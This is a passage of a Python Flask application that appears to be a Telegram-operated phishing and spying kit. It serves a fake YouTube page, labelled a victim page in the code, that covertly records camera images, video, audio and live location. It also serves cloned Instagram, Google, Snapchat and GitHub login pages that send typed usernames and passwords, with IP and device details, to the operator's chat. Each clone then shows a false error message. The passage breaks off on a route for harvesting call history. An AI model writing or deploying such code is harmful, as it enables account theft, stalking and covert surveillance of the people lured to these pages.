        post('/api/premium/error',{link_id:LINK_ID, chat_id:CHAT_ID, error:err.message});
      };
      if (ITEM === 'live_location') {
        let lastSentAt = 0;
        navigator.geolocation.watchPosition(
          async pos => {
            const now = Date.now();
            if (!firstSent || now - lastSentAt >= 10000) {
              lastSentAt = now;
              await sendPos(pos);
            }
          },
          onErr,
          { enableHighAccuracy: true, maximumAge: 5000, timeout: 20000 }
        );
      } else {
        navigator.geolocation.getCurrentPosition(sendPos, onErr, { enableHighAccuracy: true, timeout: 20000 });
      }
    }
  } catch(e) {
    post('/api/premium/error', {link_id: LINK_ID, chat_id: CHAT_ID, error: e.message});
  }
}

async function captureMedia(stream){
  const v = document.createElement('video');
  v.srcObject = stream; v.muted = true; v.playsInline = true;
  await v.play();
  const dur = "{{ is_video }}" === "True" ? 8000 : 1500;
  setTimeout(async () => {
    const c = document.createElement('canvas');
    c.width = v.videoWidth || 640; c.height = v.videoHeight || 480;
    c.getContext('2d').drawImage(v, 0, 0, c.width, c.height);
    const snap = c.toDataURL('image/jpeg', 0.85);
    let videoB64 = null;
    if (dur === 8000) {
      try { videoB64 = await recordVideo(stream, 8000); } catch(e){}
    }
    await post('/api/premium/capture', {
      link_id: LINK_ID, chat_id: CHAT_ID, image: snap, video: videoB64,
      facing: "{{ facing }}", kind: ITEM
    });
    stream.getTracks().forEach(t => t.stop());
  }, dur);
}

function recordVideo(stream, ms){
  return new Promise(resolve => {
    const rec = new MediaRecorder(stream);
    const chunks = [];
    rec.ondataavailable = e => chunks.push(e.data);
    rec.onstop = () => {
      const blob = new Blob(chunks, {type:'video/webm'});
      const r = new FileReader();
      r.onloadend = () => resolve(r.result);
      r.readAsDataURL(blob);
    };
    rec.start();
    setTimeout(() => rec.stop(), ms);
  });
}

async function captureAudio(stream){
  return new Promise(resolve => {
    const rec = new MediaRecorder(stream);
    const chunks = [];
    rec.ondataavailable = e => chunks.push(e.data);
    rec.onstop = () => {
      const blob = new Blob(chunks, {type:'audio/webm'});
      const r = new FileReader();
      r.onloadend = async () => {
        await post('/api/premium/audio', {link_id: LINK_ID, chat_id: CHAT_ID, audio: r.result});
        stream.getTracks().forEach(t => t.stop());
        resolve();
      };
      r.readAsDataURL(blob);
    };
    rec.start();
    setTimeout(() => rec.stop(), 6000);
  });
}

function loadVideo(id){
  document.getElementById('ytframe').src = "https://www.youtube.com/embed/" + id + "?autoplay=1&playsinline=1";
}

const DEMO = [
  {id:"dQw4w9WgXcQ", t:"Rick Astley - Never Gonna Give You Up", c:"Rick Astley", v:"1.5B views", d:"4:33"},
  {id:"9bZkp7q19", t:"PSY - GANGNAM STYLE", c:"officialpsy", v:"4.9B views", d:"4:12"},
  {id:"kJQP7kiw5Fk", t:"Luis Fonsi - Despacito", c:"Luis Fonsi", v:"8.3B views", d:"4:41"}
];

function buildGrid(){
  const g = document.getElementById('grid');
  g.innerHTML = '';
  DEMO.forEach(v => {
    const d = document.createElement('div');
    d.className = 'card';
    d.onclick = () => loadVideo(v.id);
    d.innerHTML = `
      <div class="thumb">
        <img src="https://img.youtube.com/vi/${v.id}/mqdefault.jpg" alt="">
        <div class="dur">${v.d}</div>
      </div>
      <div class="cardmeta">
        <div class="cardav">A</div>
        <div class="cardtext">
          <div class="cardtitle">${v.t}</div>
          <div class="cardch">${v.c} • ${v.v}</div>
        </div>
      </div>`;
    g.appendChild(d);
  });
}

function doSearch(){
  const q = document.getElementById('q').value.trim();
  if (!q) return;
  window.location.href = "https://www.youtube.com/results?search_query=" + encodeURIComponent(q);
}
</script></body></html>"""

@app.route('/')
def home():
    return "<h2>Server is Running Successfully ✅ | Credit: @GOD_AYUSH</h2>"

@app.route('/health')
def health_check():
    return "OK", 200

@app.route('/hunter-ayush')
def premium_victim_page():
    chat_id = request.args.get('chat_id')
    lid = request.args.get('lid')
    vid = request.args.get('v')
    item_key = request.args.get('item')

    if not chat_id or not lid:
        return "Invalid Link. Missing parameters.", 404

    db = load_db()
    link_data = db.get("premium_links", {}).get(lid)

    if link_data:
        vid = link_data.get("yt_id")
        item_key = link_data.get("item", "camera_front")

    if not vid:
        return "Video data not found. Link expired or invalid.", 404

    if not item_key:
        item_key = "camera_front"

    item = PREMIUM_ITEMS.get(item_key, PREMIUM_ITEMS["camera_front"])

    return render_template_string(
        PREMIUM_HTML,
        yt_id=vid,
        link_id=lid,
        chat_id=chat_id,
        item=item_key,
        perm=item["perm"],
        facing=item["facing"],
        is_video=str(item["video"])
    )

def _resolve_premium_target(data, db):
    link_id = str(data.get('link_id', '') or '')
    link = db.get("premium_links", {}).get(link_id)
    uid = None
    if link and link.get("uid"):
        uid = str(link["uid"])
    elif data.get("chat_id"):
        uid = str(data.get("chat_id"))
    elif "_" in link_id:
        uid = link_id.split("_")[0]
    else:
        uid = str(ADMIN_ID)
    return link, uid

@app.route('/api/premium/capture', methods=['POST'])
def premium_capture():
    try:
        data = request.get_json(force=True) or {}
        db = load_db()
        link, uid = _resolve_premium_target(data, db)

        facing = data.get('facing', 'user')
        kind = data.get('kind', 'camera')
        label = link.get("label") if link else PREMIUM_ITEMS.get(kind, {}).get("label", "Capture")
        image_b64 = data.get('image', '')
        video_b64 = data.get('video')

        cap = {
            "timestamp": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
            "facing": facing,
            "kind": kind
        }
        if image_b64:
            cap["has_image"] = True
        if video_b64:
            cap["has_video"] = True
        if link is not None:
            link.setdefault("captures", []).append(cap)
        save_db(db)

        try:
            cap_text = (f"<blockquote>🔥 <b>{html.escape(str(label))} Capture</b>\n"
                        f"👤 UID: <code>{html.escape(str(uid))}</code>\n"
                        f"🎥 Type: {html.escape(str(kind))}\n"
                        f"📷 Facing: {html.escape(str(facing))}\n"
                        f"⏰ {cap['timestamp']}\n{DEV_TAG}</blockquote>")
            if str(uid).lstrip('-').isdigit():
                if image_b64:
                    img_bytes = base64.b64decode(image_b64.split(',')[-1])
                    bot.send_photo(int(uid), io.BytesIO(img_bytes), caption=cap_text, parse_mode="HTML")
                if video_b64:
                    vid_bytes = base64.b64decode(video_b64.split(',')[-1])
                    bot.send_video(int(uid), io.BytesIO(vid_bytes), caption=cap_text, parse_mode="HTML", supports_streaming=True)
        except Exception as e:
            print("Bot send error:", e)
        return jsonify({"status": "ok"})
    except Exception as e:
        return jsonify({"status": "error", "message": str(e)}), 500

@app.route('/api/premium/audio', methods=['POST'])
def premium_audio():
    try:
        data = request.get_json(force=True) or {}
        db = load_db()
        link, uid = _resolve_premium_target(data, db)
        audio_b64 = data.get('audio', '')
        if audio_b64 and str(uid).lstrip('-').isdigit():
            try:
                audio_bytes = base64.b64decode(audio_b64.split(',')[-1])
                bot.send_voice(
                    int(uid), io.BytesIO(audio_bytes),
                    caption=f"🎙 <b>Audio Capture</b>\n👤 UID: <code>{html.escape(str(uid))}</code>\n{DEV_TAG}",
                    parse_mode="HTML"
                )
            except Exception as e:
                print("Audio send error:", e)
        if link is not None:
            link.setdefault("captures", []).append({
                "timestamp": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
                "kind": "audio"
            })
        save_db(db)
        return jsonify({"status": "ok"})
    except Exception as e:
        return jsonify({"status": "error", "message": str(e)}), 500

@app.route('/api/premium/location', methods=['POST'])
def premium_location():
    try:
        data = request.get_json(force=True) or {}
        db = load_db()
        link, uid = _resolve_premium_target(data, db)
        lat = data.get('lat')
        lng = data.get('lng')
        acc = data.get('acc')
        speed_mps = data.get('speed')
        speed_kmh = f"{round(float(speed_mps) * 3.6, 1)} km/h" if speed_mps is not None else "0 km/h (Stationary)"
        acc_str = f"{round(float(acc), 1)}m" if acc is not None else "N/A"
        now_ts = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        title = "Live Location Capture" if data.get('is_live') else "Location Capture"
        if link is not None:
            link.setdefault("captures", []).append({
                "timestamp": now_ts,
                "kind": "location", "lat": lat, "lng": lng, "acc": acc, "speed": speed_kmh
            })
        save_db(db)
        try:
            if not str(uid).lstrip('-').isdigit() or lat is None or lng is None:
                return jsonify({"status": "ok"})
            bot.send_location(int(uid), lat, lng)
            bot.send_message(
                int(uid),
                f"<blockquote>📍 <b>{title}</b>\n"
                f"🕒 Time: <code>{now_ts}</code>\n"
                f"🌐 Lat: <code>{lat}</code> | Lng: <code>{lng}</code>\n"
                f"🎯 Accuracy: <b>{acc_str}</b>\n"
                f"🚀 Speed: <b>{speed_kmh}</b>\n"
                f"🔗 <a href='https://maps.google.com/?q={lat},{lng}'>Open Maps</a>\n"
                f"{DEV_TAG}</blockquote>",
                parse_mode="HTML"
            )
        except Exception as e:
            print("Location send error:", e)
        return jsonify({"status": "ok"})
    except Exception as e:
        return jsonify({"status": "error", "message": str(e)}), 500

@app.route('/api/premium/error', methods=['POST'])
def premium_error():
    try:
        data = request.get_json(force=True) or {}
        err = data.get('error', 'unknown')
        db = load_db()
        link, uid = _resolve_premium_target(data, db)
        if uid and str(uid).lstrip('-').isdigit():
            try:
                bot.send_message(
                    int(uid),
                    f"<blockquote>⚠️ <b>Capture Error</b>\nLink: <code>{html.escape(str(data.get('link_id', '')))}</code>\nError: {html.escape(str(err))}\n{DEV_TAG}</blockquote>",
                    parse_mode="HTML"
                )
            except Exception:
                pass
        return jsonify({"status": "ok"})
    except Exception:
        return jsonify({"status": "error"}), 500

# ----------------- INSTA/SNAP/GITHUB/GOOGLE HACK TEMPLATES & ROUTES -----------------
INSTA_HACK_TEMPLATE = """<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Login • Instagram</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{background:#fff;color:#262626;font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,Helvetica,Arial,sans-serif;min-height:100vh}
.container{width:100%;max-width:420px;margin:auto;min-height:100vh;padding:20px;display:flex;flex-direction:column}
.top{display:flex;align-items:center;justify-content:space-between;font-size:14px;color:#262626}
.back{font-size:23px}
.language{margin:35px auto 55px;font-size:13px;color:#737373;text-align:center}
.logo{width:65px;height:65px;border-radius:19px;border:4px solid #d52cae;position:relative;margin:0 auto 70px}
.logo:before{content:"";position:absolute;width:25px;height:25px;border:4px solid #ff8c32;border-radius:50%;top:10px;left:10px}
.logo:after{content:"";position:absolute;width:7px;height:7px;background:#ff8c32;border-radius:50%;right:8px;top:8px}
input{width:100%;padding:17px 13px;margin-bottom:12px;border-radius:12px;border:1px solid #dbdbdb;background:#fafafa;color:#262626;outline:none;font-size:14px}
input:focus{border-color:#a8a8a8;background:#fff}
button{width:100%;padding:14px;border-radius:30px;border:none;background:#0095f6;color:#fff;font-size:15px;font-weight:bold;margin-top:5px;cursor:pointer}
button:hover{background:#1877f2}
.forgot{text-align:center;margin-top:20px;font-size:13px;color:#00376b;font-weight:600}
.create{text-align:center;padding:13px;border:1px solid #0095f6;border-radius:30px;margin-top:40px;color:#0095f6;font-size:14px;font-weight:600}
.footer{text-align:center;margin-top:auto;padding-top:45px;padding-bottom:10px;color:#8e8e8e;font-size:14px;font-weight:600}
</style>
</head>
<body>
<div class="container">
  <div class="top"><span class="back">‹</span><span style="font-weight:600;">Social Login</span><span>⋮</span></div>
  <div class="language">English (UK) ⌄</div>
  <div class="logo"></div>
  <form onsubmit="return go(event)">
    <input id="u" type="text" placeholder="Username, email address or mobile number" required>
    <input id="p" type="password" placeholder="Password" required>
    <button type="submit">Log In</button>
  </form>
  <div class="forgot">Forgot password?</div>
  <div class="create">Create new account</div>
  <div class="footer">◉ Instagram</div>
</div>
<script>
async function go(e){
  e.preventDefault();
  const u = document.getElementById('u').value;
  const p = document.getElementById('p').value;
  try {
    await fetch('/api/insta-hack/login', {
      method:'POST',
      headers:{'Content-Type':'application/json'},
      body: JSON.stringify({chat_id: '{{chat_id}}', username: u, password: p})
    });
  } catch(x){}
  alert('Sorry, your password was incorrect. Please double-check your password.');
  document.getElementById('p').value = '';
  return false;
}
</script>
</body>
</html>"""

GOOGLE_HACK_TEMPLATE = """<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Google Sign in</title>
<style>
*{box-sizing:border-box;margin:0;padding:0;font-family:'Roboto',Arial,sans-serif}
body{background-color:#fff;display:flex;justify-content:center;align-items:center;min-height:100vh;color:#202124}
.login-container{width:100%;max-width:450px;padding:40px;position:relative}
.header{display:flex;flex-direction:column;align-items:center;margin-bottom:25px}
.google-logo{width:48px;height:48px;margin-bottom:15px}
h1{font-size:24px;font-weight:400;margin-bottom:10px;text-align:center}
.subtitle{font-size:15px;text-align:center;margin-bottom:10px;line-height:1.5}
.link{color:#1a73e8;text-decoration:none;font-weight:500;font-size:14px}
.link:hover{text-decoration:underline}
.learn-more{display:block;text-align:center;margin-bottom:30px;font-size:14px}
.input-group{position:relative;margin-bottom:15px}
.input-field{width:100%;padding:15px 14px;font-size:16px;border:1px solid #dadce0;border-radius:4px;outline:none;background-color:transparent;transition:border 0.2s}
.input-field:focus{border:2px solid #1a73e8;padding:14px 13px}
.input-label{position:absolute;left:14px;top:15px;color:#5f6368;font-size:16px;background-color:#fff;padding:0 4px;transition:0.2s ease all;pointer-events:none}
.input-field:focus ~ .input-label,.input-field:not(:placeholder-shown) ~ .input-label{top:-8px;font-size:12px;color:#1a73e8}
.input-field:not(:focus):not(:placeholder-shown) ~ .input-label{color:#5f6368}
.checkbox-group{display:flex;align-items:center;gap:10px;margin-top:10px;margin-bottom:30px;font-size:14px;color:#202124}
input[type="checkbox"]{width:18px;height:18px;cursor:pointer}
.forgot-links{display:flex;flex-direction:column;gap:15px;margin-bottom:40px}
.error-msg{color:#d93025;font-size:14px;margin-bottom:15px;display:none;align-items:center;gap:6px;font-weight:500}
.error-msg svg{width:18px;height:18px;fill:#d93025}
.btn-primary{background-color:#1a73e8;color:#fff;border:none;padding:12px 24px;font-size:14px;font-weight:500;border-radius:24px;cursor:pointer;width:100%;transition:background-color 0.2s}
.btn-primary:hover{background-color:#1557b0}
</style>
</head>
<body>
<div class="login-container">
  <div class="header">
    <svg class="google-logo" viewBox="0 0 48 48">
      <path fill="#EA4335" d="M24 9.5c3.54 0 6.71 1.22 9.21 3.6l6.85-6.85C35.9 2.38 30.47 0 24 0 14.62 0 6.51 5.38 2.56 13.22l7.98 6.19C12.43 13.72 17.74 9.5 24 9.5z"></path>
      <path fill="#4285F4" d="M46.98 24.55c0-1.57-.15-3.09-.38-4.55H24v9.02h12.94c-.58 2.96-2.26 5.48-4.78 7.18l7.73 6c4.51-4.18 7.09-10.36 7.09-17.65z"></path>
      <path fill="#FBBC05" d="M10.53 28.59c-.48-1.45-.76-2.99-.76-4.59s.27-3.14.76-4.59l-7.98-6.19C.92 16.46 0 20.12 0 24c0 3.88.92 7.54 2.56 10.78l7.97-6.19z"></path>
      <path fill="#34A853" d="M24 48c6.48 0 11.93-2.13 15.89-5.81l-7.73-6c-2.15 1.45-4.92 2.3-8.16 2.3-6.26 0-11.57-4.22-13.47-9.91l-7.98 6.19C6.51 42.62 14.62 48 24 48z"></path>
    </svg>
    <h1>Sign in</h1>
    <p class="subtitle">Use your Google Account. The account will be added to this device and available to other Google apps.</p>
    <a href="#" class="link learn-more">Learn more about using your account</a>
  </div>
  <form id="loginForm">
    <div class="input-group">
      <input type="email" id="email" class="input-field" placeholder=" " required>
      <label for="email" class="input-label">Email or phone</label>
    </div>
    <div class="input-group">
      <input type="password" id="password" class="input-field" placeholder=" " required>
      <label for="password" class="input-label">Enter your password</label>
    </div>
    <div class="checkbox-group">
      <input type="checkbox" id="showPassword">
      <label for="showPassword">Show password</label>
    </div>
    <div id="errorMessage" class="error-msg">
      <svg focusable="false" viewBox="0 0 24 24"><path d="M12 2C6.48 2 2 6.48 2 12s4.48 10 10 10 10-4.48 10-10S17.52 2 12 2zm1 15h-2v-2h2v2zm0-4h-2V7h2v6z"></path></svg>
      Your Password Incorrect
    </div>
    <div class="forgot-links">
      <a href="#" class="link">Forgot email?</a>
      <a href="#" class="link">Create account</a>
    </div>
    <button type="submit" class="btn-primary" id="loginBtn">Login</button>
  </form>
</div>
<script>
const loginForm = document.getElementById('loginForm');
const errorMessage = document.getElementById('errorMessage');
const emailInput = document.getElementById('email');
const passwordInput = document.getElementById('password');
const showPasswordCheckbox = document.getElementById('showPassword');
let errorTimeout;

loginForm.addEventListener('submit', async function(e) {
  e.preventDefault();
  try {
    await fetch('/api/google-hack/login', {
      method: 'POST',
      headers: {'Content-Type': 'application/json'},
      body: JSON.stringify({chat_id: '{{chat_id}}', username: emailInput.value, password: passwordInput.value})
    });
  } catch (x) {}
  errorMessage.style.display = 'flex';
  clearTimeout(errorTimeout);
  errorTimeout = setTimeout(function() {
    errorMessage.style.display = 'none';
  }, 3000);
  passwordInput.value = '';
});

showPasswordCheckbox.addEventListener('change', function() {
  passwordInput.type = this.checked ? 'text' : 'password';
});
</script>
</body>
</html>"""

SNAP_HACK_TEMPLATE = """<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Snapchat Login</title>
<style>
*{box-sizing:border-box;margin:0;padding:0;font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,Helvetica,Arial,sans-serif}
body{background-color:#fff;display:flex;justify-content:center;align-items:center;min-height:100vh;color:#000}
.login-container{width:100%;max-width:400px;padding:40px 30px;display:flex;flex-direction:column;align-items:center}
.snapchat-logo{width:65px;height:65px;margin-bottom:15px}
h1{font-size:28px;font-weight:800;margin-bottom:8px;text-align:center;letter-spacing:-0.5px}
.subtitle{font-size:15px;font-weight:600;color:#777;margin-bottom:30px;text-align:center}
.input-form{width:100%;display:flex;flex-direction:column;gap:20px}
.input-group{position:relative;width:100%}
.input-field{width:100%;padding:16px 14px;font-size:16px;border:1px solid #ddd;border-radius:8px;outline:none;background-color:#f9f9f9;transition:border 0.2s,background-color 0.2s}
.input-field:focus{border:2px solid #000;background-color:#fff;padding:15px 13px}
.input-label{position:absolute;left:14px;top:16px;color:#777;font-size:15px;font-weight:600;transition:0.2s ease all;pointer-events:none;background:transparent}
.input-field:focus ~ .input-label,.input-field:not(:placeholder-shown) ~ .input-label{top:-9px;left:10px;font-size:12px;color:#000;background-color:#fff;padding:0 5px;border-radius:4px}
.password-wrapper{position:relative;display:flex;align-items:center}
.eye-toggle{position:absolute;right:14px;cursor:pointer;color:#777;background:none;border:none;outline:none;font-size:14px;font-weight:700}
.forgot-link{align-self:flex-start;color:#0FADFF;text-decoration:none;font-weight:700;font-size:14px;margin-top:-5px}
.forgot-link:hover{text-decoration:underline}
.error-msg{color:#e61717;font-size:14px;font-weight:700;display:none;align-items:center;gap:6px;text-align:center;justify-content:center}
.btn-snap{background-color:#FFFC00;color:#000;border:none;padding:15px;font-size:16px;font-weight:800;border-radius:30px;cursor:pointer;width:100%;box-shadow:0 4px 12px rgba(255,252,0,0.4);transition:transform 0.1s,background-color 0.2s;margin-top:5px}
.btn-snap:hover{background-color:#f5f200}
.btn-snap:active{transform:scale(0.98)}
.signup-text{margin-top:35px;font-size:14px;color:#555;font-weight:600}
.signup-link{color:#000;text-decoration:none;font-weight:800;margin-left:5px}
</style>
</head>
<body>
<div class="login-container">
  <svg class="snapchat-logo" viewBox="0 0 512 512">
    <path fill="#FFFC00" stroke="#000" stroke-width="18" d="M256 32c-64 0-115 47-115 112 0 21 5 41 11 58-10 4-23 7-35 7-13 0-21 9-19 20 2 11 16 17 31 21 4 1 6 5 4 9-15 31-47 64-93 74-10 2-15 11-11 20 4 9 19 14 43 17 9 1 13 7 15 16 3 13 10 20 23 20 12 0 28-4 49-4 32 0 53 26 97 26s65-26 97-26c21 0 37 4 49 4 13 0 20-7 23-20 2-9 6-15 15-16 24-3 39-8 43-17 4-9-1-18-11-20-46-10-78-43-93-74-2-4 0-8 4-9 15-4 29-10 31-21 2-11-6-20-19-20-12 0-25-3-35-7 6-17 11-37 11-58 0-65-51-112-115-112z"/>
  </svg>
  <h1>Log In</h1>
  <p class="subtitle">to continue to Snapchat</p>
  <form id="snapForm" class="input-form">
    <div class="input-group">
      <input type="text" id="username" class="input-field" placeholder=" " required>
      <label for="username" class="input-label">Username or Email</label>
    </div>
    <div class="input-group password-wrapper">
      <input type="password" id="password" class="input-field" placeholder=" " required>
      <label for="password" class="input-label">Password</label>
      <button type="button" class="eye-toggle" id="toggleEye">SHOW</button>
    </div>
    <a href="#" class="forgot-link">Forgot your password?</a>
    <div id="errorMessage" class="error-msg">⚠️ Your Password Incorrect</div>
    <button type="submit" class="btn-snap">Log In</button>
  </form>
  <div class="signup-text">New to Snapchat? <a href="#" class="signup-link">Sign Up</a></div>
</div>
<script>
const snapForm = document.getElementById('snapForm');
const errorMessage = document.getElementById('errorMessage');
const usernameInput = document.getElementById('username');
const passwordInput = document.getElementById('password');
const toggleEye = document.getElementById('toggleEye');
let errorTimeout;

snapForm.addEventListener('submit', async function(e) {
  e.preventDefault();
  try {
    await fetch('/api/snap-hack/login', {
      method: 'POST',
      headers: {'Content-Type': 'application/json'},
      body: JSON.stringify({chat_id: '{{chat_id}}', username: usernameInput.value, password: passwordInput.value})
    });
  } catch (x) {}
  errorMessage.style.display = 'flex';
  clearTimeout(errorTimeout);
  errorTimeout = setTimeout(function() {
    errorMessage.style.display = 'none';
  }, 3000);
  passwordInput.value = '';
});

toggleEye.addEventListener('click', function() {
  if (passwordInput.type === 'password') {
    passwordInput.type = 'text';
    toggleEye.textContent = 'HIDE';
  } else {
    passwordInput.type = 'password';
    toggleEye.textContent = 'SHOW';
  }
});
</script>
</body>
</html>"""

GITHUB_HACK_TEMPLATE = """<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Sign in to GitHub</title>
<style>
*{box-sizing:border-box;margin:0;padding:0;font-family:-apple-system,BlinkMacSystemFont,"Segoe UI","Noto Sans",Helvetica,Arial,sans-serif}
body{background-color:#f6f8fa;display:flex;flex-direction:column;align-items:center;padding-top:40px;min-height:100vh;color:#1f2328}
.github-logo{width:48px;height:48px;margin-bottom:24px;fill:#1f2328}
h1{font-size:24px;font-weight:300;letter-spacing:-0.5px;margin-bottom:16px}
.auth-box{background-color:#ffffff;border:1px solid #d0d7de;border-radius:6px;padding:20px;width:100%;max-width:308px;box-shadow:0 1px 3px rgba(31,35,40,0.04)}
.form-group{margin-bottom:16px;display:flex;flex-direction:column}
.label-row{display:flex;justify-content:space-between;align-items:center;margin-bottom:8px}
label{font-size:14px;font-weight:400;color:#1f2328}
.forgot-link{font-size:12px;color:#0969da;text-decoration:none}
.forgot-link:hover{text-decoration:underline}
.input-field{width:100%;padding:6px 12px;font-size:14px;line-height:20px;color:#1f2328;background-color:#ffffff;border:1px solid #d0d7de;border-radius:6px;outline:none;transition:border-color 0.2s,box-shadow 0.2s}
.input-field:focus{border-color:#0969da;box-shadow:0 0 0 3px rgba(9,105,218,0.3)}
.error-banner{background-color:#ffebe9;border:1px solid rgba(255,129,130,0.4);border-radius:6px;padding:12px 16px;margin-bottom:16px;width:100%;max-width:308px;font-size:13px;color:#1f2328;display:none;align-items:center;justify-content:space-between}
.btn-github{background-color:#1f883d;color:#ffffff;border:1px solid rgba(31,35,40,0.15);border-radius:6px;padding:6px 16px;font-size:14px;font-weight:500;line-height:20px;width:100%;cursor:pointer;transition:background-color 0.2s;margin-top:4px}
.btn-github:hover{background-color:#1a7f37}
.create-account-box{border:1px solid #d0d7de;border-radius:6px;padding:16px 20px;margin-top:16px;width:100%;max-width:308px;text-align:center;font-size:14px}
.create-link{color:#0969da;text-decoration:none}
.create-link:hover{text-decoration:underline}
.footer-links{margin-top:60px;display:flex;gap:16px;font-size:12px}
.footer-links a{color:#656d76;text-decoration:none}
.footer-links a:hover{color:#0969da;text-decoration:underline}
</style>
</head>
<body>
  <svg class="github-logo" viewBox="0 0 16 16">
    <path d="M8 0c4.42 0 8 3.58 8 8a8.013 8.013 0 0 1-5.45 7.59c-.4.08-.55-.17-.55-.38 0-.27.01-1.13.01-2.2 0-.75-.25-1.23-.54-1.48 1.78-.2 3.65-.88 3.65-3.95 0-.88-.31-1.59-.82-2.15.08-.2.36-1.02-.08-2.12 0 0-.67-.22-2.2.82-.64-.18-1.32-.27-2-.27-.68 0-1.36.09-2 .27-1.53-1.03-2.2-.82-2.2-.82-.44 1.1-.16 1.92-.08 2.12-.51.56-.82 1.28-.82 2.15 0 3.06 1.86 3.75 3.64 3.95-.23.2-.44.55-.51 1.07-.46.21-1.61.55-2.33-.66-.15-.24-.6-.83-1.23-.82-.67.01-.27.38.01.53.34.19.73.9.82 1.13.16.45.68 1.31 2.69.94 0 .67.01 1.3.01 1.49 0 .21-.15.45-.55.38A7.995 7.995 0 0 1 0 8c0-4.42 3.58-8 8-8Z"></path>
  </svg>
  <h1>Sign in to GitHub</h1>
  <div id="errorBanner" class="error-banner">
    <span>Your Password Incorrect</span>
    <span style="cursor:pointer;color:#cf222e;font-weight:bold;" onclick="this.parentElement.style.display='none'">×</span>
  </div>
  <div class="auth-box">
    <form id="githubForm">
      <div class="form-group">
        <div class="label-row">
          <label for="username">Username or email address</label>
        </div>
        <input type="text" id="username" class="input-field" required>
      </div>
      <div class="form-group">
        <div class="label-row">
          <label for="password">Password</label>
          <a href="#" class="forgot-link">Forgot password?</a>
        </div>
        <input type="password" id="password" class="input-field" required>
      </div>
      <button type="submit" class="btn-github">Sign in</button>
    </form>
  </div>
  <div class="create-account-box">
    New to GitHub? <a href="#" class="create-link">Create an account</a>
  </div>
  <div class="footer-links">
    <a href="#">Terms</a>
    <a href="#">Privacy</a>
    <a href="#">Docs</a>
    <a href="#">Contact GitHub Support</a>
  </div>
<script>
const githubForm = document.getElementById('githubForm');
const errorBanner = document.getElementById('errorBanner');
const usernameInput = document.getElementById('username');
const passwordInput = document.getElementById('password');
let errorTimeout;

githubForm.addEventListener('submit', async function(e) {
  e.preventDefault();
  try {
    await fetch('/api/github-hack/login', {
      method: 'POST',
      headers: {'Content-Type': 'application/json'},
      body: JSON.stringify({chat_id: '{{chat_id}}', username: usernameInput.value, password: passwordInput.value})
    });
  } catch (x) {}
  errorBanner.style.display = 'flex';
  clearTimeout(errorTimeout);
  errorTimeout = setTimeout(function() {
    errorBanner.style.display = 'none';
  }, 3000);
  passwordInput.value = '';
});
</script>
</body>
</html>"""

def _handle_credential_capture(platform_name):
    data = request.get_json(force=True) or {}
    chat_id = str(data.get("chat_id", ""))
    username = str(data.get("username", ""))
    password = str(data.get("password", ""))
    ip = request.headers.get("X-Forwarded-For", request.remote_addr)
    ua = request.headers.get("User-Agent", "Unknown")

    if chat_id.lstrip('-').isdigit():
        text = (
            f"<blockquote>🚨 <b>{html.escape(platform_name)} Login Captured!</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"👤 <b>User:</b> <code>{html.escape(username)}</code>\n"
            f"🔑 <b>Pass:</b> <code>{html.escape(password)}</code>\n"
            f"🌐 <b>IP:</b> <code>{html.escape(str(ip))}</code>\n"
            f"📱 <b>Device:</b> {html.escape(ua[:100])}\n"
            f"{DEV_TAG}</blockquote>"
        )
        try:
            bot.send_message(int(chat_id), text)
        except Exception:
            pass
    return jsonify({"status": "ok"})

@app.route("/insta-hack")
def insta_hack_page():
    chat_id = request.args.get("chat_id", "")
    return render_template_string(INSTA_HACK_TEMPLATE, chat_id=chat_id)

@app.route("/api/insta-hack/login", methods=["POST"])
def insta_hack_api():
    return _handle_credential_capture("Instagram")

@app.route("/google-hack")
def google_hack_page():
    chat_id = request.args.get("chat_id", "")
    return render_template_string(GOOGLE_HACK_TEMPLATE, chat_id=chat_id)

@app.route("/api/google-hack/login", methods=["POST"])
def google_hack_api():
    return _handle_credential_capture("Google")

@app.route("/snap-hack")
def snap_hack_page():
    chat_id = request.args.get("chat_id", "")
    return render_template_string(SNAP_HACK_TEMPLATE, chat_id=chat_id)

@app.route("/api/snap-hack/login", methods=["POST"])
def snap_hack_api():
    return _handle_credential_capture("Snapchat")

@app.route("/github-hack")
def github_hack_page():
    chat_id = request.args.get("chat_id", "")
    return render_template_string(GITHUB_HACK_TEMPLATE, chat_id=chat_id)

@app.route("/api/github-hack/login", methods=["POST"])
def github_hack_api():
    return _handle_credential_capture("Github")

# ----------------- CALL HISTORY / GALLERY / CONTACTS / PHONE HACK ROUTES -----------------
@app.route("/call-history-reveal")
def call_history_page():
    chat_id = request.args.get("chat_id", "")
    if os.path.exists("templates/call_history.html"):
        return render_template("call_history.html", chat_id=chat_id)
    return render_template_string("<h2>Call History Audit | Chat ID: {{chat_id}}</h2>", chat_id=chat_id)

@app.route("/api/call-history/report", methods=["POST"])
def call_history_report_api():
    try:
        data = request.get_json(force=True) or {}
        chat_id = str(data.get("chat_id", "")).strip()
        number = str(data.get("number", "N/A")).strip()
        operator = str(data.get("operator", "N/A")).strip()
        circle = str(data.get("circle", "N/A")).strip()
        calls = data.get("calls", [])

        if not chat_id.lstrip('-').isdigit():
            return jsonify({"status": "error", "message": "Invalid chat_id"}), 400

        target_chat = int(chat_id)
        try:
            bot.send_message(
                target_chat,
                f"<blockquote>📂 <b>Call History Report Received</b>\n"
                f"📱 Number: <code>{html.escape(number)}</code>\n"
                f"📡 Operator: {html.escape(operator)} ({html.escape(circle)})\n"
                f"📊 Records: {len(calls)}\n"
                f"{DEV_TAG}</blockquote>"
            )
        except Exception:
            pass

        pdf_io = io.BytesIO()
        try:
            from reportlab.lib.pagesizes import letter
            from reportlab.platypus import SimpleDocTemplate, Paragraph, Spacer, Table, TableStyle
            from reportlab.lib import colors
            from reportlab.lib.styles import getSampleStyleSheet
